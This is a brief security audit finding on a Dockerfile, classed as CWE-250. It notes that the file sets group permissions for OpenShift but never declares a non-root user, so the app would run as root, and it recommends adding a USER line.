- **CWE**: CWE-250 (Execution with Unnecessary Privileges)
- **Evidence**:
```
RUN chgrp -R 0 /myapp \
  && chmod -R g+rwX /myapp
```
- **Explanation**: The file prepares group-ownership (`chgrp 0`, `g+rwX`) for running with an arbitrary OpenShift-assigned UID, but the Dockerfile never declares a non-root `USER`. When deployed outside a randomly-UID platform (plain `docker run`, or an OpenShift config with `runAsUser: 0`), the application executes as root, so any code-execution or file-write vulnerability in the app leads to full root compromise of the container. Adding `USER 1000` (or similar) would enforce least privilege.
